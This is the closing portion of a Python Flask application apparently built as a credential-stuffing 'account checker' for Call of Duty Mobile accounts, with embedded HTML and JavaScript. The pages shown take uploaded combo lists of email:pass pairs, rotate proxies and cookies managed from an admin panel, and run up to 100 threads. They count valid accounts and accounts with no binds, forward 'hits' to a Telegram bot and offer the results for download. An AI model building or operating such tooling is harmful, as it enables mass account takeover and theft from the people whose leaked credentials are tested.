  toast('[-] Proxies cleared','var(--muted)');
}

async function saveCookies(){
  const txt=document.getElementById('cookieText').value;
  const r=await fetch('/admin/save_cookies',{method:'POST',
    headers:{'Content-Type':'application/json'},
    body:JSON.stringify({cookies:txt})});
  const d=await r.json();
  if(d.ok){
    document.getElementById('sCookies').textContent=d.count;
    toast('[+] Saved '+d.count+' cookies','var(--pink)');
  }else toast('[!] Save failed','var(--red)');
}

async function clearCookies(){
  document.getElementById('cookieText').value='';
  const r=await fetch('/admin/save_cookies',{method:'POST',
    headers:{'Content-Type':'application/json'},
    body:JSON.stringify({cookies:''})});
  const d=await r.json();
  document.getElementById('sCookies').textContent='0';
  toast('[-] Cookies cleared','var(--muted)');
}

async function uploadFile(type, input){
  const file=input.files[0]; if(!file) return;
  const fd=new FormData(); fd.append('file',file);
  const url=type==='proxy'?'/admin/upload_proxies':'/admin/upload_cookies';
  const nameEl=type==='proxy'?'proxyFileName':'cookieFileName';
  const textEl=type==='proxy'?'proxyText':'cookieText';
  const countEl=type==='proxy'?'sProxies':'sCookies';
  const r=await fetch(url,{method:'POST',body:fd});
  const d=await r.json();
  if(d.ok){
    document.getElementById(nameEl).textContent=file.name+' ('+d.count+' lines)';
    const content=await file.text();
    document.getElementById(textEl).value=content;
    document.getElementById(countEl).textContent=d.count;
    toast('[+] Loaded '+d.count+' entries',type==='proxy'?'var(--gold)':'var(--pink)');
  }else toast('[!] Upload failed','var(--red)');
}
</script>
</body>
</html>"""

# ══════════════════════════════════════════════════════════════════════════════
# HTML — MAIN CHECKER
# ══════════════════════════════════════════════════════════════════════════════
HTML_CHECKER = r"""<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8"/>
<meta name="viewport" content="width=device-width,initial-scale=1"/>
<title>EXILED CODM CHECKER</title>
<link href="https://fonts.googleapis.com/css2?family=Share+Tech+Mono&family=Rajdhani:wght@600;700&family=JetBrains+Mono:wght@400;700&display=swap" rel="stylesheet"/>
<style>
:root{
  --bg:#0d0a14;--bg2:#100d1a;--card:#131020;--card2:#171225;
  --border:#2a1f3d;--border2:#3d2d5a;
  --gold:#e8a020;--pink:#c44f8a;--purple:#7c3aed;--blue:#2d7ff9;
  --green:#22c55e;--red:#ef4444;--yellow:#eab308;--cyan:#06b6d4;
  --muted:#5a4a7a;--text:#d8c8f0;--text2:#9a88c0;--radius:8px;
  --glow-pink:0 0 14px rgba(196,79,138,.35);
  --glow-gold:0 0 14px rgba(232,160,32,.35);
  --glow-blue:0 0 12px rgba(45,127,249,.3);
}
*{box-sizing:border-box;margin:0;padding:0}
html,body{min-height:100%;background:var(--bg);color:var(--text);
  font-family:'Rajdhani',sans-serif;font-weight:700}
body::before{content:'';position:fixed;inset:0;
  background:repeating-linear-gradient(0deg,transparent,transparent 2px,rgba(20,0,50,.05) 2px,rgba(20,0,50,.05) 4px);
  pointer-events:none;z-index:9999}

/* ── NAV ── */
.nav{
  position:sticky;top:0;z-index:200;
  background:rgba(13,10,20,.95);border-bottom:1px solid var(--border2);
  padding:0 20px;height:56px;
  display:flex;align-items:center;justify-content:space-between;
  backdrop-filter:blur(12px)
}
.nav-logo{font-family:'Share Tech Mono',monospace;font-size:1.15rem;letter-spacing:3px;
  color:#fff;text-shadow:0 0 18px rgba(45,127,249,.7)}
.nav-logo span{color:var(--gold);text-shadow:0 0 18px rgba(232,160,32,.7)}
.nav-right{display:flex;align-items:center;gap:10px}

/* hamburger */
.hamburger{
  background:none;border:1px solid var(--border2);border-radius:5px;
  cursor:pointer;padding:8px 10px;display:flex;flex-direction:column;
  gap:4px;transition:border-color .2s
}
.hamburger:hover{border-color:var(--pink)}
.hamburger span{display:block;width:18px;height:2px;background:var(--text2);
  transition:background .2s;border-radius:2px}
.hamburger:hover span{background:var(--pink)}

/* dropdown menu */
.menu-wrap{position:relative}
.menu-dropdown{
  position:absolute;top:calc(100% + 8px);right:0;
  background:var(--card2);border:1px solid var(--border2);border-radius:8px;
  min-width:180px;padding:6px;
  opacity:0;pointer-events:none;transform:translateY(-6px);
  transition:opacity .18s,transform .18s;z-index:300
}
.menu-dropdown.open{opacity:1;pointer-events:all;transform:translateY(0)}
.menu-item{
  display:block;padding:10px 14px;border-radius:5px;
  font-family:'JetBrains Mono',monospace;font-size:.68rem;letter-spacing:1px;
  text-transform:uppercase;color:var(--text2);text-decoration:none;
  transition:background .15s,color .15s;cursor:pointer
}
.menu-item:hover{background:rgba(196,79,138,.12);color:var(--pink)}
.menu-item.active{color:var(--gold)}
.menu-sep{height:1px;background:var(--border);margin:4px 0}

/* STATUS BADGE */
.status-badge{
  display:inline-flex;align-items:center;gap:7px;
  padding:5px 13px;border-radius:3px;font-size:.58rem;letter-spacing:2px;
  text-transform:uppercase;font-family:'JetBrains Mono',monospace;border:1px solid
}
.badge-idle   {background:rgba(90,74,122,.12);color:var(--muted);border-color:var(--border2)}
.badge-running{background:rgba(34,197,94,.08);color:var(--green);border-color:rgba(34,197,94,.4);
  box-shadow:0 0 10px rgba(34,197,94,.2)}
.pulse{width:6px;height:6px;border-radius:50%;background:currentColor;flex-shrink:0}
@keyframes pulse{0%,100%{opacity:1;transform:scale(1)}50%{opacity:.4;transform:scale(.8)}}

.wrap{max-width:1260px;margin:0 auto;padding:20px 16px}

/* PH clock */
.ph-clock{text-align:right}
.ph-flag{font-size:.65rem;letter-spacing:2px;color:var(--muted);
  font-family:'JetBrains Mono',monospace;margin-bottom:2px}
.ph-time{font-size:1.4rem;color:var(--gold);font-family:'Share Tech Mono',monospace;
  text-shadow:var(--glow-gold);letter-spacing:2px}
.ph-date{font-size:.6rem;color:var(--muted);font-family:'JetBrains Mono',monospace;margin-top:2px}

/* subheader */
.subhdr{display:flex;align-items:center;justify-content:space-between;
  margin-bottom:20px;flex-wrap:wrap;gap:10px}
.subhdr-left{display:flex;align-items:center;gap:14px;flex-wrap:wrap}

/* ── CARDS ── */
.cards{display:grid;grid-template-columns:repeat(auto-fit,minmax(148px,1fr));gap:10px;margin-bottom:16px}
.card{
  background:var(--card);border:1px solid var(--border);
  border-top:2px solid var(--accent,var(--pink));
  border-radius:var(--radius);padding:16px 14px;
  position:relative;overflow:hidden;transition:border-color .2s,box-shadow .2s
}
.card:hover{border-color:var(--accent,var(--pink));box-shadow:0 0 16px rgba(196,79,138,.1)}
.card::after{
  content:'';position:absolute;top:0;right:0;width:60px;height:60px;
  background:radial-gradient(circle at top right,var(--icon-bg,rgba(196,79,138,.08)),transparent 70%);
  pointer-events:none
}
.card-icon{margin-bottom:8px}
.card-label{font-size:.52rem;letter-spacing:3px;text-transform:uppercase;
  color:var(--muted);margin-bottom:4px;font-family:'JetBrains Mono',monospace}
.card-value{font-size:1.85rem;font-weight:700;color:var(--accent,var(--pink));
  font-family:'Share Tech Mono',monospace;line-height:1;
  text-shadow:0 0 12px var(--accent-glow,rgba(196,79,138,.4))}
.card-sub{font-size:.58rem;color:var(--muted);margin-top:6px;
  display:flex;align-items:center;gap:5px;font-family:'JetBrains Mono',monospace}
.dot{width:5px;height:5px;border-radius:50%;background:var(--accent,var(--pink));flex-shrink:0}

.c-gold  {--accent:var(--gold);  --icon-bg:rgba(232,160,32,.08); --accent-glow:rgba(232,160,32,.4)}
.c-pink  {--accent:var(--pink);  --icon-bg:rgba(196,79,138,.08); --accent-glow:rgba(196,79,138,.4)}
.c-green {--accent:var(--green); --icon-bg:rgba(34,197,94,.08);  --accent-glow:rgba(34,197,94,.4)}
.c-red   {--accent:var(--red);   --icon-bg:rgba(239,68,68,.08);  --accent-glow:rgba(239,68,68,.4)}
.c-cyan  {--accent:var(--cyan);  --icon-bg:rgba(6,182,212,.08);  --accent-glow:rgba(6,182,212,.4)}
.c-yellow{--accent:var(--yellow);--icon-bg:rgba(234,179,8,.08);  --accent-glow:rgba(234,179,8,.4)}
.c-purple{--accent:var(--purple);--icon-bg:rgba(124,58,237,.08); --accent-glow:rgba(124,58,237,.4)}
.c-blue  {--accent:var(--blue);  --icon-bg:rgba(45,127,249,.08); --accent-glow:rgba(45,127,249,.4)}
.c-muted {--accent:var(--muted); --icon-bg:rgba(90,74,122,.08);  --accent-glow:rgba(90,74,122,.3)}

/* ── PROGRESS ── */
.prog-wrap{background:var(--card);border:1px solid var(--border);
  border-radius:var(--radius);padding:16px;margin-bottom:14px;position:relative}
.prog-hdr{display:flex;justify-content:space-between;margin-bottom:10px;
  font-size:.58rem;color:var(--muted);letter-spacing:2px;font-family:'JetBrains Mono',monospace}
.prog-bar-bg{background:rgba(255,255,255,.05);border-radius:3px;height:8px;overflow:hidden;
  border:1px solid var(--border)}
.prog-bar{height:100%;border-radius:2px;
  background:linear-gradient(90deg,var(--pink),var(--purple),var(--gold));
  box-shadow:0 0 8px rgba(196,79,138,.5);transition:width .4s ease;width:0%}
.prog-stats{display:flex;gap:20px;margin-top:10px;flex-wrap:wrap}
.prog-stat{font-size:.58rem;color:var(--muted);font-family:'JetBrains Mono',monospace}
.prog-stat span{color:var(--text);font-weight:700}

/* ── CONTROLS ── */
.controls{background:var(--card);border:1px solid var(--border);
  border-radius:var(--radius);padding:18px;margin-bottom:14px}
.ctrl-title{font-size:.58rem;letter-spacing:3px;text-transform:uppercase;
  color:var(--muted);margin-bottom:14px;font-family:'JetBrains Mono',monospace;
  display:flex;align-items:center;gap:8px}
.ctrl-title::before{content:'//';color:var(--pink);opacity:.6}

.field label{font-size:.52rem;letter-spacing:2px;text-transform:uppercase;
  color:var(--muted);display:block;margin-bottom:5px;font-family:'JetBrains Mono',monospace}
.field input[type=number],.field input[type=text]{
  width:100%;background:rgba(7,4,16,.8);border:1px solid var(--border2);
  border-radius:4px;padding:9px 12px;color:var(--text);
  font-family:'JetBrains Mono',monospace;font-weight:700;font-size:.8rem;
  outline:none;transition:border-color .2s,box-shadow .2s
}
.field input:focus{border-color:var(--pink);box-shadow:0 0 8px rgba(196,79,138,.2)}
.thread-hint{font-size:.52rem;color:var(--muted);margin-top:4px;font-family:'JetBrains Mono',monospace}
.thread-hint b{color:var(--gold)}

.ctrl-grid{display:grid;grid-template-columns:1fr 1fr 1fr;gap:12px;align-items:end}
@media(max-width:700px){.ctrl-grid{grid-template-columns:1fr}}

/* tg */
.tg-section{background:rgba(7,4,16,.5);border:1px solid var(--border);
  border-radius:6px;padding:14px;margin-top:12px}
.tg-title{font-size:.52rem;letter-spacing:3px;text-transform:uppercase;
  color:var(--cyan);font-family:'JetBrains Mono',monospace;
  margin-bottom:10px;display:flex;align-items:center;gap:6px}
.tg-title::before{content:'[TG]';opacity:.6}
.tg-grid{display:grid;grid-template-columns:1fr 1fr;gap:12px}
@media(max-width:700px){.tg-grid{grid-template-columns:1fr}}
.tg-note{font-size:.52rem;color:var(--muted);font-family:'JetBrains Mono',monospace;margin-top:6px}

/* uploads — combo only */
.upload-wrap{margin-top:14px}
.upload-box{
  background:rgba(7,4,16,.6);border:1.5px dashed var(--border2);
  border-radius:6px;padding:18px;text-align:center;cursor:pointer;
  transition:border-color .2s,background .2s;max-width:340px
}
.upload-box:hover{border-color:var(--pink);background:rgba(196,79,138,.04)}
.upload-box input[type=file]{display:none}
.upload-ascii{font-family:'JetBrains Mono',monospace;font-size:.95rem;
  color:var(--pink);margin-bottom:6px;opacity:.8}
.upload-label{font-size:.52rem;letter-spacing:2px;text-transform:uppercase;
  color:var(--muted);font-family:'JetBrains Mono',monospace}
.upload-name{font-size:.6rem;color:var(--green);margin-top:4px;
  word-break:break-all;font-family:'JetBrains Mono',monospace}

/* admin hint */
.admin-hint{
  font-size:.56rem;color:var(--muted);font-family:'JetBrains Mono',monospace;
  margin-top:10px;padding:8px 12px;background:rgba(90,74,122,.08);
  border:1px solid var(--border);border-radius:4px
}
.admin-hint a{color:var(--pink);text-decoration:none}
.admin-hint a:hover{text-decoration:underline}

/* buttons */
.btn-row{display:flex;gap:10px;margin-top:16px;flex-wrap:wrap}
.btn{padding:10px 22px;border-radius:4px;border:1px solid;cursor:pointer;
  font-family:'JetBrains Mono',monospace;font-weight:700;font-size:.72rem;
  letter-spacing:1px;text-transform:uppercase;transition:all .15s}
.btn:active{transform:scale(.97)}
.btn:disabled{opacity:.35;cursor:not-allowed}
.btn-start{background:rgba(196,79,138,.12);color:var(--pink);border-color:rgba(196,79,138,.45)}
.btn-start:hover:not(:disabled){background:rgba(196,79,138,.25);box-shadow:var(--glow-pink)}
.btn-stop{background:rgba(239,68,68,.1);color:var(--red);border-color:rgba(239,68,68,.4)}
.btn-stop:hover:not(:disabled){background:rgba(239,68,68,.2)}
.btn-reset{background:rgba(90,74,122,.1);color:var(--muted);border-color:var(--border2)}
.btn-reset:hover:not(:disabled){background:rgba(90,74,122,.2)}
.btn-dl{background:rgba(232,160,32,.1);color:var(--gold);border-color:rgba(232,160,32,.4)}
.btn-dl:hover:not(:disabled){background:rgba(232,160,32,.22);box-shadow:var(--glow-gold)}

/* ── LOG ── */
.log-wrap{background:var(--card);border:1px solid var(--border);border-radius:var(--radius);overflow:hidden}
.log-hdr{padding:12px 16px;border-bottom:1px solid var(--border);
  display:flex;align-items:center;justify-content:space-between;background:rgba(7,4,16,.5)}
.log-title{font-size:.58rem;letter-spacing:3px;text-transform:uppercase;
  color:var(--muted);font-family:'JetBrains Mono',monospace;
  display:flex;align-items:center;gap:8px}
.log-title::before{content:'//';color:var(--pink);opacity:.6}
.log-body{height:320px;overflow-y:auto;padding:10px 14px;
  font-family:'JetBrains Mono',monospace;font-size:.66rem;background:rgba(4,2,10,.6)}
.log-body::-webkit-scrollbar{width:4px}
.log-body::-webkit-scrollbar-thumb{background:var(--border2);border-radius:2px}
.log-line{padding:3px 0;border-bottom:1px solid rgba(255,255,255,.03);
  display:flex;gap:10px;align-items:flex-start}
.log-ts{color:var(--muted);flex-shrink:0;font-size:.58rem;padding-top:1px}
.log-msg{flex:1;word-break:break-all;line-height:1.5}
.log-codm   {color:var(--gold)}
.log-valid  {color:var(--green)}
.log-invalid{color:var(--red)}
.log-error  {color:var(--yellow)}
.log-warn   {color:var(--cyan)}
.log-info   {color:var(--muted)}

::-webkit-scrollbar{width:4px}
::-webkit-scrollbar-track{background:var(--bg)}
::-webkit-scrollbar-thumb{background:var(--border2);border-radius:2px}

/* toast */
#toast{position:fixed;bottom:20px;right:20px;background:var(--card2);
  border:1px solid var(--border2);border-radius:5px;padding:10px 18px;
  font-size:.68rem;font-family:'JetBrains Mono',monospace;
  opacity:0;pointer-events:none;transition:opacity .3s;z-index:9998}
#toast.show{opacity:1}

.section-gap{margin-bottom:14px}
</style>
</head>
<body>

<!-- NAV -->
<nav class="nav">
  <div class="nav-logo">EXI<span>LED</span> CODM</div>
  <div class="nav-right">
    <div id="statusBadge" class="status-badge badge-idle">
      <span class="pulse" style="animation:none"></span>
      <span id="statusText">IDLE</span>
    </div>
    <div class="menu-wrap">
      <button class="hamburger" onclick="toggleMenu()" aria-label="Menu">
        <span></span><span></span><span></span>
      </button>
      <div class="menu-dropdown" id="menuDropdown">
        <a class="menu-item active" href="/">[ ~ ] Checker</a>
        <div class="menu-sep"></div>
        <a class="menu-item" href="/admin/login">[ # ] Admin Dashboard</a>
      </div>
    </div>
  </div>
</nav>

<div class="wrap">

  <!-- SUBHEADER -->
  <div class="subhdr">
    <div class="subhdr-left">
      <div>
        <div style="font-family:'Share Tech Mono',monospace;font-size:1.1rem;letter-spacing:2px;color:var(--text)">
          Account Checker
        </div>
        <div style="font-size:.55rem;letter-spacing:4px;text-transform:uppercase;
          color:var(--muted);font-family:'JetBrains Mono',monospace;margin-top:2px">
          Web Interface — @Xailed
        </div>
      </div>
    </div>
    <div class="ph-clock">
      <div class="ph-flag">[PH] Philippines</div>
      <div class="ph-time" id="phTime">--:--:-- --</div>
      <div class="ph-date" id="phDate">--- --, ----</div>
    </div>
  </div>

  <!-- STAT CARDS -->
  <div class="cards section-gap">
    <div class="card c-gold">
      <div class="card-icon">
        <svg width="20" height="20" viewBox="0 0 24 24" fill="none">
          <rect x="3" y="3" width="18" height="18" rx="3" stroke="#e8a020" stroke-width="1.8"/>
          <path d="M7 12h10M7 8h10M7 16h6" stroke="#e8a020" stroke-width="1.5" stroke-linecap="round"/>
        </svg>
      </div>
      <div class="card-label">Total Loaded</div>
      <div class="card-value" id="cTotal">0</div>
      <div class="card-sub"><span class="dot"></span><span id="cChecked">0</span>&nbsp;checked</div>
    </div>
    <div class="card c-green">
      <div class="card-icon">
        <svg width="20" height="20" viewBox="0 0 24 24" fill="none">
          <circle cx="12" cy="12" r="9" stroke="#22c55e" stroke-width="1.8"/>
          <path d="M8 12l3 3 5-5" stroke="#22c55e" stroke-width="1.8" stroke-linecap="round" stroke-linejoin="round"/>
        </svg>
      </div>
      <div class="card-label">Valid Accounts</div>
      <div class="card-value" id="cValid">0</div>
      <div class="card-sub"><span class="dot"></span>logged in</div>
    </div>
    <div class="card c-pink">
      <div class="card-icon">
        <svg width="20" height="20" viewBox="0 0 24 24" fill="none">
          <path d="M12 2C7.03 2 3 6.03 3 11c0 3.1 1.53 5.84 3.88 7.54L6 21l2.5-1.5A9 9 0 1012 2z" stroke="#c44f8a" stroke-width="1.8"/>
          <path d="M9 11h6M12 8v6" stroke="#c44f8a" stroke-width="1.5" stroke-linecap="round"/>
        </svg>
      </div>
      <div class="card-label">Has CODM</div>
      <div class="card-value" id="cCodm">0</div>
      <div class="card-sub"><span class="dot"></span>game installed</div>
    </div>
    <div class="card c-muted">
      <div class="card-icon">
        <svg width="20" height="20" viewBox="0 0 24 24" fill="none">
          <circle cx="12" cy="12" r="9" stroke="#5a4a7a" stroke-width="1.8"/>
          <path d="M9 9l6 6M15 9l-6 6" stroke="#5a4a7a" stroke-width="1.5" stroke-linecap="round"/>
        </svg>
      </div>
      <div class="card-label">No CODM</div>
      <div class="card-value" id="cNoCodm">0</div>
      <div class="card-sub"><span class="dot"></span>no game data</div>
    </div>
    <div class="card c-cyan">
      <div class="card-icon">
        <svg width="20" height="20" viewBox="0 0 24 24" fill="none">
          <path d="M12 2l2.5 5 5.5.8-4 3.9.95 5.5L12 14.5 7.05 17.2l.95-5.5L4 7.8 9.5 7z" stroke="#06b6d4" stroke-width="1.7" stroke-linejoin="round"/>
        </svg>
      </div>
      <div class="card-label">Clean</div>
      <div class="card-value" id="cClean">0</div>
      <div class="card-sub"><span class="dot"></span>no binds</div>
    </div>
    <div class="card c-yellow">
      <div class="card-icon">
        <svg width="20" height="20" viewBox="0 0 24 24" fill="none">
          <path d="M10.29 3.86L1.82 18a2 2 0 001.71 3h16.94a2 2 0 001.71-3L13.71 3.86a2 2 0 00-3.42 0z" stroke="#eab308" stroke-width="1.7"/>
          <path d="M12 9v4M12 17h.01" stroke="#eab308" stroke-width="1.8" stroke-linecap="round"/>
        </svg>
      </div>
      <div class="card-label">Not Clean</div>
      <div class="card-value" id="cNotClean">0</div>
      <div class="card-sub"><span class="dot"></span>has binds</div>
    </div>
    <div class="card c-red">
      <div class="card-icon">
        <svg width="20" height="20" viewBox="0 0 24 24" fill="none">
          <circle cx="12" cy="12" r="9" stroke="#ef4444" stroke-width="1.8"/>
          <path d="M9 9l6 6M15 9l-6 6" stroke="#ef4444" stroke-width="1.5" stroke-linecap="round"/>
        </svg>
      </div>
      <div class="card-label">Invalid</div>
      <div class="card-value" id="cInvalid">0</div>
      <div class="card-sub"><span class="dot"></span>wrong creds</div>
    </div>
    <div class="card c-blue">
      <div class="card-icon">
        <svg width="20" height="20" viewBox="0 0 24 24" fill="none">
          <path d="M13 2L3 14h9l-1 8 10-12h-9l1-8z" stroke="#2d7ff9" stroke-width="1.7" stroke-linejoin="round"/>
        </svg>
      </div>
      <div class="card-label">Speed</div>
      <div class="card-value" id="cSpeed">0</div>
      <div class="card-sub"><span class="dot"></span>accs/sec</div>
    </div>
  </div>

  <!-- PROGRESS -->
  <div class="prog-wrap section-gap">
    <div class="prog-hdr">
      <span>PROGRESS</span>
      <span id="pctTxt">0.0%</span>
    </div>
    <div class="prog-bar-bg"><div class="prog-bar" id="progBar"></div></div>
    <div class="prog-stats">
      <div class="prog-stat">ELAPSED&nbsp;<span id="elapsed">0s</span></div>
      <div class="prog-stat">ETA&nbsp;<span id="eta">---</span></div>
      <div class="prog-stat">THREADS&nbsp;<span id="threadsTxt">---</span></div>
      <div class="prog-stat">ERRORS&nbsp;<span id="cErrors">0</span></div>
    </div>
  </div>

  <!-- CONTROLS -->
  <div class="controls section-gap">
    <div class="ctrl-title">Config</div>
    <div class="ctrl-grid">
      <div class="field">
        <label>Threads (1-100)</label>
        <input type="number" id="threads" value="10" min="1" max="100"/>
        <div class="thread-hint">
          <b>1-10</b> Safe &nbsp;|&nbsp;<b>11-30</b> Medium &nbsp;|&nbsp;
          <b>31-60</b> Fast &nbsp;|&nbsp;<b>61-100</b> Max
        </div>
      </div>
    </div>

    <!-- COMBO ONLY -->
    <div class="upload-wrap">
      <div class="field" style="margin-bottom:8px">
        <label>Combo File <span style="color:var(--red)">*</span></label>
      </div>
      <div class="upload-box" onclick="document.getElementById('comboFile').click()">
        <input type="file" id="comboFile" accept=".txt" onchange="handleUpload('combo',this)"/>
        <div class="upload-ascii">[.TXT]</div>
        <div class="upload-label">Combo File — email:pass or user:pass</div>
        <div class="upload-name" id="comboName">no file selected</div>
      </div>
      <div class="admin-hint">
        Proxies and cookies are managed in the
        <a href="/admin/login">Admin Dashboard</a> — no need to upload here.
      </div>
    </div>

    <!-- TELEGRAM -->
    <div class="tg-section">
      <div class="tg-title">Telegram Hit Notifier</div>
      <div class="tg-grid">
        <div class="field">
          <label>Bot Token</label>
          <input type="text" id="tgToken" placeholder="leave blank to disable"/>
        </div>
        <div class="field">
          <label>Chat ID</label>
          <input type="text" id="tgChatId" placeholder="your telegram chat id"/>
        </div>
      </div>
      <div class="tg-note">CODM hits will be sent to your Telegram. Leave blank to disable.</div>
    </div>

    <div class="btn-row">
      <button class="btn btn-start" id="btnStart" onclick="startCheck()">[ &gt; ] START</button>
      <button class="btn btn-stop"  id="btnStop"  onclick="stopCheck()" disabled>[ # ] STOP</button>
      <button class="btn btn-reset" id="btnReset" onclick="resetCheck()">[ ~ ] RESET</button>
      <button class="btn btn-dl"    id="btnDl"    onclick="downloadResults()" disabled>[ ↓ ] DOWNLOAD RESULTS</button>
    </div>
  </div>

  <!-- LOG -->
  <div class="log-wrap">
    <div class="log-hdr">
      <span class="log-title">Live Log</span>
      <span style="font-size:.52rem;color:var(--muted);font-family:'JetBrains Mono',monospace">last 120 entries</span>
    </div>
    <div class="log-body" id="logBody"></div>
  </div>

</div>

<div id="toast"></div>
<script>
const uploadedFiles = {combo:null};

function toggleMenu(){
  document.getElementById('menuDropdown').classList.toggle('open');
}
document.addEventListener('click', e=>{
  const wrap = document.querySelector('.menu-wrap');
  if(wrap && !wrap.contains(e.target)){
    document.getElementById('menuDropdown').classList.remove('open');
  }
});

async function handleUpload(field, input){
  const file = input.files[0]; if(!file) return;
  const fd = new FormData(); fd.append(field, file);
  const r = await fetch('/upload',{method:'POST',body:fd});
  const d = await r.json();
  if(d.ok && d.files[field]){
    uploadedFiles[field] = d.files[field];
    document.getElementById('comboName').textContent = file.name;
    toast('[+] Uploaded: '+file.name, 'var(--green)');
  } else {
    toast('[!] Upload failed','var(--red)');
  }
}

async function startCheck(){
  if(!uploadedFiles.combo){toast('[!] Upload a combo file first','var(--red)');return;}
  const threads  = parseInt(document.getElementById('threads').value)||10;
  const tgToken  = document.getElementById('tgToken').value.trim();
  const tgChatId = document.getElementById('tgChatId').value.trim();
  const r = await fetch('/start',{
    method:'POST',
    headers:{'Content-Type':'application/json'},
    body: JSON.stringify({threads, combo_file:uploadedFiles.combo, tg_token:tgToken, tg_chat_id:tgChatId})
  });
  const d = await r.json();
  if(!d.ok){ toast('[!] '+(d.msg||'Error'),'var(--red)'); }
  else { toast('[>] Check started','var(--green)'); }
}

async function stopCheck(){
  const r = await fetch('/stop',{method:'POST'});
  const d = await r.json();
  if(d.ok){ toast('[-] Stopping...','var(--yellow)'); }
  else { toast('[!] '+(d.msg||'Not running'),'var(--red)'); }
}

async function resetCheck(){
  const r = await fetch('/reset',{method:'POST'});
  const d = await r.json();
  if(!d.ok){toast('[!] '+d.msg,'var(--red)');return;}
  clearUI(); toast('[~] Reset complete','var(--cyan)');
}

function downloadResults(){
  window.location.href='/download_results';
}

function clearUI(){
  ['cTotal','cChecked','cValid','cCodm','cNoCodm','cClean','cNotClean','cInvalid','cSpeed','cErrors']
    .forEach(id=>document.getElementById(id).textContent='0');
  document.getElementById('progBar').style.width='0%';
  document.getElementById('pctTxt').textContent='0.0%';
  document.getElementById('elapsed').textContent='0s';
  document.getElementById('eta').textContent='---';
  document.getElementById('logBody').innerHTML='';
  prevLogCount=0;
  document.getElementById('btnDl').disabled=true;
}

function fmtTime(s){
  s=Math.max(0,s);
  if(s<60) return s+'s';
  const m=Math.floor(s/60),sec=s%60;
  if(m<60) return m+'m '+sec+'s';
  return Math.floor(m/60)+'h '+(m%60)+'m';
}

function toast(msg, color='var(--pink)'){
  const t=document.getElementById('toast');
  t.textContent=msg; t.style.borderColor=color; t.style.color=color;
  t.classList.add('show'); setTimeout(()=>t.classList.remove('show'),2800);
}

function tagClass(tag){
  return {codm:'log-codm',valid:'log-valid',invalid:'log-invalid',
    error:'log-error',warn:'log-warn',info:'log-info'}[tag]||'log-info';
}

function escHtml(s){
  return String(s).replace(/&/g,'&amp;').replace(/</g,'&lt;').replace(/>/g,'&gt;');
}

let prevLogCount=0;

async function poll(){
  try{
    const r=await fetch('/status');
    const d=await r.json();

    document.getElementById('phTime').textContent=d.ph_time;
    document.getElementById('phDate').textContent=d.ph_date;
    document.getElementById('cTotal').textContent=(d.total||0).toLocaleString();
    document.getElementById('cChecked').textContent=(d.checked||0).toLocaleString();
    document.getElementById('cValid').textContent=(d.valid||0).toLocaleString();
    document.getElementById('cCodm').textContent=(d.has_codm||0).toLocaleString();
    document.getElementById('cNoCodm').textContent=(d.no_codm||0).toLocaleString();
    document.getElementById('cClean').textContent=(d.clean||0).toLocaleString();
    document.getElementById('cNotClean').textContent=(d.not_clean||0).toLocaleString();
    document.getElementById('cInvalid').textContent=(d.invalid||0).toLocaleString();
    document.getElementById('cErrors').textContent=(d.errors||0).toLocaleString();
    document.getElementById('cSpeed').textContent=d.speed.toFixed(2);
    document.getElementById('threadsTxt').textContent=d.threads;

    const pct=d.pct||0;
    document.getElementById('progBar').style.width=pct+'%';
    document.getElementById('pctTxt').textContent=pct.toFixed(1)+'%';
    document.getElementById('elapsed').textContent=fmtTime(d.elapsed||0);
    document.getElementById('eta').textContent=d.eta>0?fmtTime(d.eta):'---';

    const badge=document.getElementById('statusBadge');
    const txt=document.getElementById('statusText');
    const pulse=badge.querySelector('.pulse');
    if(d.running){
      badge.className='status-badge badge-running';
      txt.textContent='RUNNING';
      pulse.style.animation='pulse 1s infinite';
    }else{
      badge.className='status-badge badge-idle';
      txt.textContent='IDLE';
      pulse.style.animation='none';
    }

    document.getElementById('btnStart').disabled=d.running;
    document.getElementById('btnStop').disabled=!d.running;
    document.getElementById('btnDl').disabled=!d.has_results;

    if(d.logs && d.logs.length!==prevLogCount){
      prevLogCount=d.logs.length;
      const body=document.getElementById('logBody');
      body.innerHTML=d.logs.map(l=>`
        <div class="log-line">
          <span class="log-ts">[${l.ts}]</span>
          <span class="log-msg ${tagClass(l.tag)}">${escHtml(l.msg)}</span>
        </div>`).join('');
    }
  }catch(e){console.warn(e);}
  setTimeout(poll,900);
}

poll();
</script>
</body>
</html>"""

# ── WSGI compat ────────────────────────────────────────────────────────────────
application = app

if __name__ == "__main__":
    port = int(os.environ.get("PORT", 5000))
    print(f"EXILED CODM CHECKER — @xailed")
    print(f"Open http://localhost:{port}")
    app.run(host="0.0.0.0", port=port, debug=False, threaded=True)
